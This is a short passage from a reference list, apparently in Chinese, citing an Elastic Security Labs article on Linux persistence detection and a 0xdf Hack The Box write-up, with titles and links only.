- [36] [Elastic Security Labs — Linux 检测工程：持久化机制](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB：MakeSense](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
